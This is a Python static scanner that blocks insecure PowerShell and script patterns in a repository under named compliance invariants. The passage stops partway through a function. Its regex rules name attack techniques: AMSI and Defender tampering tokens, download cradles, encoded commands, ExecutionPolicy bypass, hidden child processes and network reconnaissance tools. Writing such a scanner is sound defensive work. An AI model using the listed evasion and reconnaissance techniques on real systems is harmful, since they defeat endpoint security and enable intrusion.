#!/usr/bin/env python3
"""NIPR code-safety guard (DEC-NIPR).

Enforces the 7 non-overridable NIPR invariants across PowerShell, Python,
shell scripts, workflows, and generated paste bundles:
  1. Zero -ExecutionPolicy Bypass / Unrestricted, and zero Set-ExecutionPolicy (any value), anywhere (defensive clearing
     of inherited PSExecutionPolicyPreference is allowed).
  2. Zero inline C# compilation (Add-Type -MemberDefinition/-TypeDefinition,
     csc.exe, CodeDomProvider). No allowlist: the old Anax window's DPI/AUMID P/Invoke went with the
     Windows Forms window (engine-v86, the Administrator 2026-12-11).
  3. Zero .ps1 script execution or staging under %TEMP% (GetTempPath / $env:TEMP).
  4. Zero hardcoded tenant/OneDrive paths ('OneDrive - United States Air Force',
     or non-placeholder https://<tenant>.example/sites/<name> in code).
  5. Zero Invoke-Expression (iex, also at the end of a pipeline),
     [ScriptBlock]::Create, $ExecutionContext.InvokeCommand.InvokeScript /
     NewScriptBlock, -EncodedCommand, Kind = 'base64' paste embeds,
     base64-encoded .zip/binary blobs, literal >256-char base64 payloads
     decoded with FromBase64String or embedded as data URIs,
     or TLS downgrade (-bor 3072, Ssl3, Tls, Tls11, or the values 48/192/768).
  6. Mandatory security-reviewer comment block directly above any
     -WindowStyle Hidden or WScript.Shell .lnk creation explaining its benign
     GUI-host purpose: a comment with the marker "SECURITY-REVIEWER:" (or
     "NIPR-6 reviewer:") and a reason after it.
  AMSI (permanent static guard, code NIPR-AMSI): all PowerShell sources and paste bundles (*.ps1, *.psm1, *.psd1, *.txt
     outside tests/) never use hidden child PowerShell (CreateNoWindow, powershell/pwsh -Command,
     -WindowStyle Hidden with -Command, numeric -WindowStyle 1, ProcessWindowStyle::Hidden, or
     -WindowStyle Hidden without both -File and a SECURITY-REVIEWER comment), BindingFlags NonPublic reflection,
     Add-Type -MemberDefinition/-TypeDefinition or DllImport, rogue runspaces
     (RunspaceFactory/CreateRunspace/[powershell]::Create outside the Invoke-AnaxRunspace helper), Assembly::Load,
     split/concatenated base64 in FromBase64String, PowerShell code payloads in here-strings, or literal 'Bypass' token
     strings.
A PowerShell line that ends with a backtick continues on the next line: the
invariants 2, 3, 5 and 7 read the joined statement. Only files under tests/
may hold negative fixtures (invariants 2 to 7 skip them; invariant 1 does not).
  7. Bounded network timeouts & proxy DefaultNetworkCredentials isolation
     (no unbounded System.Net.WebClient; no UseDefaultCredentials = $true).
  RECON (permanent static guard, code NIPR-RECON, AGENTS.md "No reconnaissance"):
     zero host/port probes (Test-Connection/Test-NetConnection/Test-WSMan), ping
     commands or Win32_PingStatus, DNS/name lookups, network-map tools, raw sockets
     (except localhost Loopback TcpListener), Active Directory/ADSI searches, or
     remote-computer sessions/-ComputerName in PowerShell sources and paste bundles; also (2026-12-07) tenant-wide
     PnP listings, Entra/M365 group cmdlets, tenant search, Graph /users /groups /devices, getusereffectivepermissions,
     host posture reads (Get-HotFix, Get-WinEvent, Get-EventLog, AppLocker, firewall, netsh, HKLM policy,
     Win32_Product) and Get-PnPFlow -AsAdmin.
  ELEV (code NIPR-ELEV): zero elevation requests (Start-Process -Verb RunAs, runas.exe, #Requires -RunAsAdministrator,
     an administrator-role check) in PowerShell sources and paste bundles: fleet apps run as the signed-in user.
  TAMPER (code NIPR-TAMPER): zero AMSI or Defender tampering or posture reads (AmsiUtils, amsiInitFailed,
     AmsiScanBuffer, Set-/Add-/Remove-MpPreference, Get-MpPreference, Get-MpComputerStatus).
  Download cradle (code NIPR-5): zero DownloadString / DownloadData calls (code fetched at run time to run in memory).
  FIPS (code NIPR-FIPS): zero explicit FIPS-unsafe .NET *Managed crypto classes (SHA1Managed, SHA256Managed,
     SHA384Managed, SHA512Managed, RIPEMD160Managed, AesManaged, RijndaelManaged) in PowerShell sources and paste
     bundles outside tests/ (::Create(), *CryptoServiceProvider and Get-FileHash are allowed).
There is no per-line exemption: a NIPR finding is fixed in the code (AGENTS.md hard rule 8; review of #395, 2026-12-07).

Usage:
    python3 scripts/nipr_guard.py [paths...]   # scan repo tracked files or paths
    python3 scripts/nipr_guard.py --test       # run self-test
Prevents: NIPR/MDE cyber compliance violations and insecure script patterns
Network: none.
Writes: none.
Credentials: none.
Standard library only.
"""
from __future__ import annotations

import argparse
import pathlib
import re
import subprocess
import sys
import tempfile

ROOT = pathlib.Path(__file__).resolve().parent.parent

SCAN_SUFFIXES = {".ps1", ".psm1", ".psd1", ".py", ".sh", ".yml", ".yaml", ".txt"}
SKIP_PREFIXES = (
    ".git/",
    "docs/",
    "ref/",
    "node_modules/",
    ".venv/",
)
SELF_REL = "scripts/nipr_guard.py"

# Invariant 1: ExecutionPolicy Bypass / Unrestricted and Unblock-File / Zone.Identifier removal
# PowerShell takes any unique prefix of -ExecutionPolicy (from -ex), the alias -EP, a colon or spaces before the
# value, and a quoted value.
RE_EXEC_BYPASS = re.compile(
    r"(?i)(?:(?<![\w-])-(?:EP|Ex(?:e(?:c(?:u(?:t(?:i(?:o(?:n(?:P(?:o(?:l(?:i(?:cy?)?)?)?)?)?)?)?)?)?)?)?)?)"
    r"(?:\s*:\s*|\s+)['\"]?(?:Bypass|Unrestricted)\b"
    r"|Set-ExecutionPolicy\s+[^\r\n]*\b(?:Bypass|Unrestricted)\b)"
)
# Any Set-ExecutionPolicy call changes the device policy (the Administrator, decision 14, 2026-12-09), whatever the value.
RE_SET_EXECPOLICY = re.compile(r"(?i)(?<![\w-])Set-ExecutionPolicy\b")
RE_UNBLOCK = re.compile(
    r"(?i)(?:\bUnblock-File\b"
    r"|(?:Remove-Item|Clear-Content|del|erase|ri|clc)\b[^\r\n]*Zone\.Identifier\b"
    r"|Zone\.Identifier\b[^\r\n]*(?:Remove-Item|Clear-Content)\b)"
)

# Invariant 2: Inline C# compilation (Add-Type -AssemblyName is allowed)
RE_INLINE_CS = re.compile(
    r"(?i)(?:Add-Type\s+[^\r\n]*-(?:MemberDef(?:inition)?|TypeDef(?:inition)?|CodeDomProvider)\b"
    r"|\bcsc\.exe\b)"
)
# Splatting: a hashtable key for Add-Type (@{ TypeDefinition = ... }; Add-Type @p).
RE_INLINE_CS_SPLAT = re.compile(r"(?i)(?:^|[@{;(\s])['\"]?(?:MemberDefinition|TypeDefinition)['\"]?\s*=")

# Invariant 3: %TEMP% .ps1 execution/staging
RE_TEMP_PS1 = re.compile(
    r"(?i)(?:(?:GetTempPath\(\)|\$env:(?:TEMP|TMP)|%TEMP%)[^\r\n]*\.ps1\b"
    r"|\.ps1[^\r\n]*(?:GetTempPath\(\)|\$env:(?:TEMP|TMP)|%TEMP%))"
)

# Invariant 4: Hardcoded OneDrive / tenant paths
RE_HARDCODED_ONEDRIVE = re.compile(r"(?i)OneDrive\s*-\s*United\s+States\s+Air\s+Force")
RE_HARDCODED_SITE = re.compile(r"(?i)https://usaf\.dps\.mil/(?:sites|teams)/([A-Za-z0-9._-]+)")
PLACEHOLDER_SITE_SLUGS = {"example", "sample", "test-site", "your-site", "team-site", "demo"}

# Invariant 5: Dynamic code execution, encoded commands, base64 PS paste embeds & TLS downgrade
# iex as a command: followed by a space, "(", ";", ")", "}", "|" or the line end (so "$c | iex" is caught; "iex/x" in
# prose is not a command).
RE_IEX = re.compile(r"(?i)(?:\bInvoke-Expression\b|(?<![\w$-])iex(?=[\s();|}]|$))")
RE_SB_CREATE = re.compile(
    r"(?i)(?:\[ScriptBlock\]::Create\s*\(|\bInvokeCommand\s*\.\s*(?:InvokeScript|NewScriptBlock)\s*\()"
)
# TLS 1.0 is the enum value Tls (not Tls12/Tls13); the numbers are Ssl3 (48), Tls (192) and Tls11 (768).
RE_TLS_DOWNGRADE = re.compile(
    r"(?i)(?:-bor\s*3072\b|SecurityProtocolType\]\s*::\s*['\"]?(?:Ssl3|Tls|Tls11)\b"
    r"|SecurityProtocol\s*=\s*(?:\[[^\]]*\]\s*)?\(?\s*(?:48|192|768)\b"
    r"|SecurityProtocolType\]\s*\(?\s*(?:48|192|768)\b"
    r"|-bor\s*\(?\s*(?:48|192|768)\b|(?:SecurityProtocol\s*=|SecurityProtocolType\])\s*['\"](?:Ssl3|Tls|Tls11)['\"])"
)
RE_ENCODED_CMD = re.compile(
    r"(?i)(?:(?<![A-Za-z0-9_-])-(?:Encoded(?:Command|Comman|Comma|Comm|Com|Co|C)?|Encode|Encod|Enco|Enc|EC)\b"
    r"|\b(?:powershell|pwsh)(?:\.exe)?\b[^\r\n]*\s-e\s+[A-Za-z0-9+/=]{16,})"
)
BASE64_MAX_LITERAL_LEN = 256
RE_BASE64_KIND = re.compile(r"(?i)\bKind\s*=\s*['\"]base64['\"]")
RE_BASE64_ZIP_BLOB = re.compile(r"(?<![A-Za-z0-9+/])UEsDB[A-Za-z0-9+/]{15,}={0,2}")
RE_BASE64_DATA_URI = re.compile(
    r"(?i)data:[A-Za-z0-9.+/-]+(?:;[^;,'\"\s]+)*;base64,[A-Za-z0-9+/=]{257,}"
)
RE_FROMBASE64_CALL = re.compile(r"(?i)\bFromBase64String\s*\(")
RE_FROMBASE64_LITERAL = re.compile(
    r"(?i)\bFromBase64String\s*\(\s*\(?\s*['\"][A-Za-z0-9+/=\s]{257,}['\"]"
)
RE_BASE64_LONG_LITERAL = re.compile(r"['\"]([A-Za-z0-9+/]{257,}={0,2})['\"]")
RE_BASE64_BLOCK_LINE = re.compile(r"^[A-Za-z0-9+/]{40,}={0,2}$")

# Invariant 6: -WindowStyle Hidden & WScript.Shell .lnk creation
RE_HIDDEN_OR_LNK = re.compile(
    r"(?i)(?:-WindowStyle\s+Hidden\b|WScript\.Shell\b|CreateShortcut\s*\()"
)
# A fixed marker and a reason after it (a common word such as "console" in any comment is not enough).
RE_REVIEWER_COMMENT = re.compile(r"(?i)(?:SECURITY[- ]REVIEWER|NIPR-6\s+reviewer)\s*:\s*\S.{9,}")

# Invariant 7: Unbounded WebClient & DefaultNetworkCredentials leak
RE_WEBCLIENT = re.compile(
    r"(?i)(?:New-Object\s+[^\r\n]*Net\.WebClient\b|\[(?:System\.)?Net\.WebClient\]::new\b)"
)
RE_DEFAULT_CREDS_TRUE = re.compile(r"(?i)UseDefaultCredentials\s*=\s*\$true\b")

# No-reconnaissance guard (AGENTS.md "No reconnaissance"; migrated from anax/scripts/no_recon.py).
RECON_RULES: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("host or port test", re.compile(r"(?i)\b(?:Test-Connection|Test-NetConnection|Test-WSMan)\b|(?<![\w$./-])tnc(?=\s+[^=\s])")),
    ("ping", re.compile(r"(?i)(?:(?<![/\w.-])(?:ping\.exe\b|ping(?=\s+[^=\s]))|\bWin32_PingStatus\b|\bNetworkInformation\.Ping\b)")),
    ("name lookup", re.compile(
        r"(?i)\b(?:Resolve-DnsName|nslookup|GetHostEntry|GetHostAddresses|GetHostByName)\b|\[(?:System\.)?Net\.Dns\]"
    )),
    ("network map", re.compile(
        r"(?i)\b(?:Get-NetNeighbor|Get-NetRoute|Find-NetRoute|Get-NetTCPConnection"
        r"|tracert|pathping|nbtstat|netstat|arp|nmap|portqry|nltest)\b"
        r"|\bnet(?:\.exe)?\s+(?:view|user|group|localgroup|accounts|share|session)\b|\bqwinsta\b"
    )),
    ("raw socket", re.compile(r"(?i)\bSockets\.(?:TcpClient|UdpClient|TcpListener|Socket)\b")),
    ("directory search", re.compile(
        r"(?i)\bGet-AD(?:User|Computer|Group|Object|Domain|Forest|OrganizationalUnit|DomainController"
        r"|Trust|Site|Subnet|RootDSE|ServiceAccount|Principal|Account|Replication|FineGrained|DefaultDomain)[A-Za-z]*\b"
        r"|\bDirectory(?:Searcher|Entry)\b|\[adsi(?:searcher)?\]"
    )),
    ("other computer", re.compile(r"(?i)\b(?:New-PSSession|Enter-PSSession|New-CimSession)\b|(?<!\w)-ComputerName\b"
        r"|(?<![\w-])-(?:Cn|Compu(?:t(?:e(?:r(?:N(?:a(?:m)?)?)?)?)?)?)(?![\w-])")),
    # Added 2026-12-07 (the Administrator, host/recon rule set item 8): tenant-wide, directory, search and posture reads.
    ("tenant-wide listing", re.compile(r"(?i)\bGet-PnP(?:TenantSite|SiteCollection|HubSite)[A-Za-z]*\b")),
    ("Entra or Microsoft 365 group listing", re.compile(
        r"(?i)\bGet-PnP(?:AzureAD|EntraID|Microsoft365Group)[A-Za-z]*\b"
    )),
    ("tenant search", re.compile(r"(?i)\b(?:Submit-PnPSearchQuery|Get-PnPSiteSearchQueryResults)\b|/_api/search\b")),
    ("Graph directory listing", re.compile(
        r"(?i)graph\.microsoft\.[a-z]+/[^\s'\"]*?/(?:users|groups|devices)\b|(?<![\w/])(?:v1\.0|beta)/(?:users|groups|devices)\b"
    )),
    ("effective permissions probe", re.compile(r"(?i)\bgetusereffectivepermissions\b")),
    ("host posture read", re.compile(
        r"(?i)\b(?:Get-HotFix|Get-WinEvent|Get-EventLog|Get-AppLockerPolicy|Get-NetFirewall[A-Za-z]*|netsh"
        r"|Win32_Product|Win32_QuickFixEngineering)\b|\bwhoami(?:\.exe)?\b[^\r\n|;]*\s/(?:groups|all|priv)\b"
        r"|\b(?:HKLM:?|HKEY_LOCAL_MACHINE)[\\/]+(?:SOFTWARE[\\/]+(?:WOW6432Node[\\/]+)?)?Policies\b"
    )),
    ("flow listing as admin", re.compile(r"(?i)\bGet-PnPFlow\b[^\r\n]*\s-AsA[A-Za-z]*\b")),
)
# Localhost ephemeral port binding for local HTML WebBridge is not network reconnaissance.
# Elevation (NIPR-ELEV) and AMSI/Defender tampering (NIPR-TAMPER) (the Administrator, 2026-12-07, fleet guard):
# fleet apps run as the signed-in user and never touch the endpoint's security tools (AGENTS.md hard rules 2 and 5).
ELEV_RULES: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("RunAs elevation", re.compile(r"(?i)(?<![\w-])-Verb\s*:?\s*['\"]?RunAs\b|\brunas(?:\.exe)?\s+/")),
    ("administrator role check", re.compile(r"(?i)WindowsBuiltInRole\]\s*::\s*['\"]?Administrator\b")),
)
TAMPER_RULES: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("AMSI tampering", re.compile(r"(?i)\b(?:AmsiUtils|amsiInitFailed|AmsiScanBuffer|amsiContext)\b")),
    ("Defender settings change", re.compile(r"(?i)\b(?:Set|Add|Remove)-MpPreference\b")),
    ("Defender posture read", re.compile(r"(?i)\b(?:Get-MpPreference|Get-MpComputerStatus|Get-MpThreatDetection)\b")),
)
# "#Requires -RunAsAdministrator" is a comment to the lexer, so scan_text reads it on the raw line.
RE_REQUIRES_ADMIN = re.compile(r"(?i)^\s*#requires\s+[^\r\n]*-RunAsAdministrator\b")
# Download cradle: code fetched at run time to run in memory (WebClient.DownloadString and friends).
RE_DOWNLOAD_CRADLE = re.compile(r"(?i)\.\s*Download(?:String|Data)(?:Async|TaskAsync)?\s*\(")
# Explicit FIPS-unsafe .NET Framework *Managed crypto classes (throw InvalidOperationException under Windows FIPS;
# ::Create(), *CryptoServiceProvider and Get-FileHash pass with FIPS on per VM and NIPR evidence 2026-12-16).
FIPS_MANAGED_CLASSES: tuple[str, ...] = (
    "SHA1Managed",
    "SHA256Managed",
    "SHA384Managed",
    "SHA512Managed",
    "RIPEMD160Managed",
    "AesManaged",
    "RijndaelManaged",
)
RE_FIPS_MANAGED = re.compile(r"(?i)\b(?:" + "|".join(FIPS_MANAGED_CLASSES) + r")\b")
RE_LOOPBACK_LISTENER = re.compile(
    r"(?i)\bSockets\.TcpListener\s*\(\s*"
    r"(?:\[(?:System\.)?Net\.IPAddress\]::Loopback|['\"]127\.0\.0\.1['\"])"
)


# AMSI guard: patterns that Defender/AMSI flags in PowerShell sources and paste bundles.
AMSI_SUFFIXES = {".ps1", ".psm1", ".psd1", ".txt"}
AMSI_EXEMPT_DIRS = {"tests"}
RE_CREATE_NO_WINDOW = re.compile(r"(?i)\bCreateNoWindow\b")
RE_CMD_PARAM = re.compile(r"(?i)(?<![\w-])-(?:Command|Comman|Comma|Comm|Com|Co|C)(?![\w-])")
RE_CHILD_PS = re.compile(r"(?i)\b(?:powershell|pwsh)(?:\.exe)?\b")
RE_HIDDEN_STYLE = re.compile(
    r"(?i)(?:(?<![\w-])-(?:WindowStyle|WindowStyl|WindowSty|WindowSt|WindowS|Window|Windo|Wind|Win|Wi|W)"
    r"\s*[:\s]\s*['\"]?(?:Hidden|1)\b"
    r"|ProcessWindowStyle\]\s*::\s*Hidden\b)"
)
RE_NONPUBLIC = re.compile(r"(?i)\bNonPublic\b")
RE_DLLIMPORT = re.compile(r"(?i)\bDllImport\b")
RE_ROGUE_RUNSPACE = re.compile(
    r"(?i)\bRunspaceFactory\b|\bCreateRunspace(?:Pool)?\b"
    r"|\[(?:(?:System\.)?Management\.Automation\.)?powershell\]\s*::\s*Create\b"
)
RE_ANAX_RUNSPACE_HELPER = re.compile(r"(?i)^\s*function\s+Invoke-AnaxRunspace\b")
RE_ASSEMBLY_LOAD = re.compile(
    r"(?i)(?:\[(?:System\.)?Reflection\.Assembly\]\s*::\s*Load"
    r"|\[(?:System\.)?AppDomain\]\s*::\s*CurrentDomain\s*\.\s*Load\s*\()"
)
RE_SPLIT_BASE64 = re.compile(r"(?i)\bFromBase64String\s*\([^\n]*(?:\+|-join\b)")
RE_SPLIT_BASE64_ML = re.compile(r"(?i)\bFromBase64String\s*\([^)]{0,400}(?:\+|-join\b)", re.S)
RE_BYPASS_LITERAL = re.compile(r"""(?i)['"]\s*Bypass\s*['"]|['"]\s*By\s*['"]\s*\+\s*['"]\s*pass\s*['"]""")
RE_HERESTRING_OPEN_S = re.compile(r"@'$")
RE_HERESTRING_OPEN_D = re.compile(r'@"$')
RE_HERESTRING_CLOSE_S = re.compile(r"^'@")
RE_HERESTRING_CLOSE_D = re.compile(r'^"@')
RE_PS_CODE_PAYLOAD = re.compile(
    r"(?i)(?:\b(?:param\s*\(|function\s+[A-Za-z]|Add-Type\b|Invoke-[A-Za-z]+\b"
    r"|Start-Process\b|Import-Module\b|Connect-PnPOnline\b)"
    r"|\[System(?:\.[A-Za-z0-9_]+)+\]\s*::)"
)


def _amsi_in_scope(rel_path: str) -> bool:
    """Return True if rel_path is a PowerShell source or paste bundle subject to AMSI checks (not top-level tests/)."""
    if pathlib.PurePosixPath(rel_path).suffix.lower() not in AMSI_SUFFIXES:
        return False
    return not _is_test_file(rel_path)


def _step_ps_quoted(text: str, pos: int, stack: list[str], top: str) -> int:
    """Advance one character step inside a PowerShell 'sq' or 'dq' quoted string.

    Args:
        text: PowerShell source slice.
        pos: current 0-based index into text.
        stack: active delimiter stack with top in {'sq', 'dq'}.
        top: current active quote token ('sq' or 'dq').

    Returns:
        Next 0-based character index after consuming the token/escape at pos.
    """
    n, ch = len(text), text[pos]
    if top == "sq":
        if ch == "'":
            if pos + 1 < n and text[pos + 1] == "'":
                return pos + 2
            stack.pop()
        return pos + 1
    if ch == "`" and pos + 1 < n:
        return pos + 2
    if text[pos:pos + 2] == "$(":
        stack.append("sub")
        return pos + 2
    if ch == '"':
        if pos + 1 < n and text[pos + 1] == '"':
            return pos + 2
        stack.pop()
    return pos + 1


RE_PS_EXPR_BEFORE_SQ = re.compile(r"(?:^|[^A-Za-z0-9_])(?:-[A-Za-z]+|return|throw|in)$", re.I)


def _step_ps_char(text: str, pos: int, stack: list[str]) -> int:
    """Advance one character in PowerShell code tracking quotes and nested subexpressions.

    Args:
        text: raw PowerShell snippet.
        pos: 0-based index of the current character.
        stack: active parser context markers ('sq', 'dq', 'sub', 'par').

    Returns:
        Next 0-based character index after consuming the token/escape at pos.
    """
    n, ch = len(text), text[pos]
    top = stack[-1] if stack else ""
    if top in {"sq", "dq"}:
        return _step_ps_quoted(text, pos, stack, top)
    if ch == "`" and pos + 1 < n:
        return pos + 2
    if ch == "'":
        is_apos = 0 < pos < n - 1 and text[pos - 1].isalpha() and text[pos + 1].isalpha()
        if not (is_apos and not RE_PS_EXPR_BEFORE_SQ.search(text[:pos])):
            stack.append("sq")
        return pos + 1
    if ch == '"':
        stack.append("dq")
    elif top in {"sub", "par"} and ch == "(":
        stack.append("par")
    elif top in {"sub", "par"} and ch == ")":
        stack.pop()
    return pos + 1


def _scan_helper_braces(
    code: str,
    start: int,
    in_helper: bool,
    pending_open: bool,
    depth: int,
    stack: list[str] | None = None,
) -> tuple[bool, bool, int, bool, list[str]]:
    """Advance Invoke-AnaxRunspace brace-depth state across one non-comment code line.

    Args:
        code: non-comment PowerShell code text for the line (with closer prefix cleared).
        start: character offset in code where scanning begins.
        in_helper: whether we are currently inside the helper function body.
        pending_open: whether function Invoke-AnaxRunspace was seen and awaits its opening brace.
        depth: current brace nesting depth inside the helper body.
        stack: optional active quote/subexpression stack carried across lines.

    Returns:
        Tuple of (in_helper, pending_open, depth, line_in_helper, updated_stack).
    """
    line_in = in_helper
    qstack = list(stack) if stack is not None else []
    i = start
    while i < len(code):
        if qstack and qstack[-1] in {"sq", "dq"}:
            i = _step_ps_char(code, i, qstack)
            continue
        ch = code[i]
        if ch == "@" and i + 1 < len(code) and code[i + 1] in "'\"" and code[i + 2:].strip() == "":
            break
        if ch == "{":
            if pending_open:
                in_helper, pending_open, depth, line_in = True, False, 1, True
            elif in_helper:
                depth += 1
            i += 1
        elif ch == "}" and in_helper:
            depth -= 1
            if depth == 0:
                in_helper = False
                qstack = []
                if code[i + 1:].strip():
                    return False, False, 0, False, qstack
            i += 1
        else:
            i = _step_ps_char(code, i, qstack)
    return in_helper, pending_open, depth, line_in, qstack


def _herestring_opener(slice_text: str) -> re.Pattern[str] | None:
    """Return the closing regex if slice_text ends with an unquoted PowerShell @' or @" opener.

    Args:
        slice_text: full physical line or the tail after a closing here-string delimiter.

    Returns:
        Compiled closing delimiter regex for @' or @", or None when no opener is present.
    """
    stack: list[str] = []
    pos, n = 0, len(slice_text)
    while pos < n:
        if not stack or stack[-1] in {"sub", "par"}:
            ch = slice_text[pos]
            if ch == "#" and (pos == 0 or slice_text[pos - 1].isspace() or slice_text[pos - 1] == ";"):
                return None
            if not stack and ch == "@" and pos + 1 < n and slice_text[pos + 1] in "'\"":
                if slice_text[pos + 2:].strip() == "":
                    return RE_HERESTRING_CLOSE_S if slice_text[pos + 1] == "'" else RE_HERESTRING_CLOSE_D
                pos += 2
                continue
        pos = _step_ps_char(slice_text, pos, stack)
    return None


def _iter_herestring_lines(lines: list[str]) -> tuple[list[tuple[int, int]], dict[int, int]]:
    """Return here-string body (line_idx, here_start_idx) pairs and closing delimiter offsets.

    Args:
        lines: full list of lines in the file.

    Returns:
        Tuple of (body (idx, here_start) list, closers dict {closing_idx: end_offset}).
    """
    result: list[tuple[int, int]] = []
    closers: dict[int, int] = {}
    in_here = False
    here_start = 0
    close_re: re.Pattern[str] | None = None
    for idx, line in enumerate(lines):
        if not in_here:
            opener = _herestring_opener(line)
            if opener is not None:
                in_here, here_start, close_re = True, idx, opener
        else:
            m = close_re.match(line) if close_re is not None else None
            if m is not None:
                in_here = False
                closers[idx] = m.end()
                opener = _herestring_opener(line[m.end():])
                if opener is not None:
                    in_here, here_start, close_re = True, idx, opener
            else:
                result.append((idx, here_start))
    return result, closers


def _herestring_body_lines(lines: list[str]) -> set[int]:
    """Return 0-based line indices strictly inside PowerShell here-string bodies."""
    pairs, _ = _iter_herestring_lines(lines)
    return {idx for idx, _ in pairs}


def _anax_runspace_lines(
    rel_path: str, lines: list[str], suffix: str, here_lines: set[int], here_closers: dict[int, int] | None = None
) -> set[int]:
    """Return 0-based line indices inside the brace-delimited body of function Invoke-AnaxRunspace.

    Args:
        rel_path: relative path to the file being scanned (only engine/ and .txt may host the helper).
        lines: full list of source lines in the file.
        suffix: lower-case file suffix.
        here_lines: line indices inside here-string bodies.
        here_closers: optional map of here-string closing line index to post-delimiter offset.

    Returns:
        Set of 0-based line indices inside the Invoke-AnaxRunspace function body.
    """
    norm = rel_path.replace("\\", "/").lower()
    if suffix != ".txt" and not norm.startswith("engine/"):
        return set()
    closers = here_closers or {}
    allowed: set[int] = set()
    in_helper, pending_open, depth = False, False, 0
    quote_stack: list[str] = []
    for idx, raw in enumerate(lines):
        if idx in here_lines or is_comment_line(raw, suffix):
            continue
        code = _code_part(raw, skip_prefix=closers.get(idx, 0))
        start = 0
        if not in_helper and not pending_open:
            m = RE_ANAX_RUNSPACE_HELPER.match(code)
            if not m:
                continue
            pending_open, start, quote_stack = True, m.end(), []
        in_helper, pending_open, depth, line_in, quote_stack = _scan_helper_braces(
            code, start, in_helper, pending_open, depth, quote_stack
        )
        if line_in:
            allowed.add(idx)
    return allowed


RE_HIDDEN_EXPLICIT = re.compile(r"(?i)(?<![\w-])-WindowStyle\s+Hidden\b")
RE_TXT_QUOTED_COMMENT = re.compile(r"^'\s*#(?:[^']|'')*'\s*,?$")
RE_TXT_QUOTED_REVIEWER = re.compile(
    r"(?i)^'\s*#\s*(?:SECURITY[- ]REVIEWER|NIPR-6\s+reviewer)\s*:(?:[^']|'')*'\s*,?$"
)
RE_TXT_EMBEDDED_LINE = re.compile(r"^'((?:[^']|'')*)'\s*,?$")
_SAFE_PS_FLAGS = (
    r"(?:-(?:NoProfile|NoLogo|NonInteractive|STA|MTA|NoExit"
    r"|WindowStyle\s+Hidden"
    r"|ExecutionPolicy\s+(?:RemoteSigned|AllSigned|Default|Restricted))\s+)*"
)
_SAFE_FILE_ARG_SQ = (
    r"""(?:"[A-Za-z0-9_./\\: -]+\.ps1"|[A-Za-z0-9_./\\:-]+\.ps1\b"""
    r"""|"?\$[A-Za-z_][A-Za-z0-9_:]*"?"""
    r"""|"'\s*\+\s*\$[A-Za-z_][A-Za-z0-9_:]*\s*\+\s*'")"""
)
_SAFE_FILE_ARG_DQ = r"(?:[A-Za-z0-9_./\\:-]+\.ps1\b|\$[A-Za-z_][A-Za-z0-9_:]*)"
_SAFE_ARG_EXPR = (
    rf"(?:\(\s*'{_SAFE_PS_FLAGS}-File\s+{_SAFE_FILE_ARG_SQ}'\s*\)"
    rf"|'{_SAFE_PS_FLAGS}-File\s+{_SAFE_FILE_ARG_SQ}'"
    rf'|"{_SAFE_PS_FLAGS}-File\s+{_SAFE_FILE_ARG_DQ}")'
)
_SAFE_SP_EXE = r"(?:(?:powershell|pwsh)(?:\.exe)?|\$[A-Za-z_][A-Za-z0-9_:]*|\(\s*Get-PowerShellExe\s*\))"
_SAFE_SP_FLAG = r"(?:-WindowStyle\s+Hidden|-PassThru|-Wait)"
RE_SAFE_HIDDEN_ASSIGN = re.compile(
    rf"(?i)^\$[A-Za-z_][A-Za-z0-9_.:]*\s*=\s*{_SAFE_ARG_EXPR}$"
)
RE_SAFE_HIDDEN_START = re.compile(
    rf"(?i)^(?:\$[A-Za-z_][A-Za-z0-9_:]*\s*=\s*)?(?:Start-Process|saps)\s+"
    rf"(?:-FilePath\s+)?{_SAFE_SP_EXE}\s+"
    rf"(?:{_SAFE_SP_FLAG}\s+)*"
    rf"(?:-(?:ArgumentList|ArgList)\s+{_SAFE_ARG_EXPR}|{_SAFE_PS_FLAGS}-File\s+{_SAFE_FILE_ARG_SQ})"
    rf"(?:\s+{_SAFE_SP_FLAG})*$"
)
RE_HIDDEN_DISALLOWED_OPS = re.compile(r"[|{}&]|\$\(")


def _is_allowed_hidden_file_launcher(
    statement: str, has_reviewer: bool, has_cmd: bool, suffix: str = ""
) -> bool:
    """Return True only when explicit -WindowStyle Hidden is on a clean PowerShell -File launcher with reviewer comment.

    Args:
        statement: PowerShell statement text without trailing comments.
        has_reviewer: True when a SECURITY-REVIEWER / NIPR-6 reviewer comment precedes the line.
        has_cmd: True when a -Command parameter is present on the statement.
        suffix: lower-case file extension.

    Returns:
        True when the statement strictly matches an allowlisted hidden PowerShell -File launcher.
    """
    if not has_reviewer or has_cmd:
        return False
    raw = statement.strip()
    if suffix == ".txt":
        m_emb = RE_TXT_EMBEDDED_LINE.fullmatch(raw)
        if m_emb:
            raw = m_emb.group(1).replace("''", "'")
    code = _code_part(raw).strip()
    if not code or ";" in code or "#" in code or "\n" in code or "\r" in code:
        return False
    if re.match(r"(?i)^try\s*\{", code) and code.endswith("}"):
        code = re.sub(r"(?i)^try\s*\{", "", code)[:-1].strip()
    if RE_HIDDEN_DISALLOWED_OPS.search(code):
        return False
    all_hidden = RE_HIDDEN_STYLE.findall(code)
    explicit_hidden = RE_HIDDEN_EXPLICIT.findall(code)
    if not explicit_hidden or len(explicit_hidden) > 2 or len(all_hidden) != len(explicit_hidden):
        return False
    return bool(RE_SAFE_HIDDEN_ASSIGN.fullmatch(code) or RE_SAFE_HIDDEN_START.fullmatch(code))


def _is_txt_reviewer_line(statement: str, suffix: str) -> bool:
    """Return True when statement is an embedded single-quoted SECURITY-REVIEWER comment line in a .txt paste."""
    return suffix == ".txt" and bool(RE_TXT_QUOTED_REVIEWER.fullmatch(statement.strip()))


def _amsi_statement_findings(
    statement: str,
    rel_path: str = "",
    is_anax_helper: bool = False,
    has_reviewer: bool = False,
    suffix: str = "",
) -> list[str]:
    """Return the AMSI finding messages for one statement of PowerShell or paste code.

    Args:
        statement: one statement (a raw line or a joined backtick-continued statement) without its comment.
        rel_path: relative path to the file being scanned.
        is_anax_helper: True when the statement is inside the Invoke-AnaxRunspace function body.
        has_reviewer: True when a SECURITY-REVIEWER / NIPR-6 reviewer comment precedes the line.
        suffix: lower-case file extension.

    Returns:
        List of finding messages (empty when the statement is clean).
    """
    msgs: list[str] = []
    txt_rev = _is_txt_reviewer_line(statement, suffix)
    if RE_CREATE_NO_WINDOW.search(statement):
        msgs.append("hidden child process (CreateNoWindow) forbidden")
    has_cmd = bool(RE_CMD_PARAM.search(statement))
    if has_cmd and RE_CHILD_PS.search(statement):
        msgs.append("child PowerShell with -Command forbidden")
    elif has_cmd and RE_HIDDEN_STYLE.search(statement) and not txt_rev:
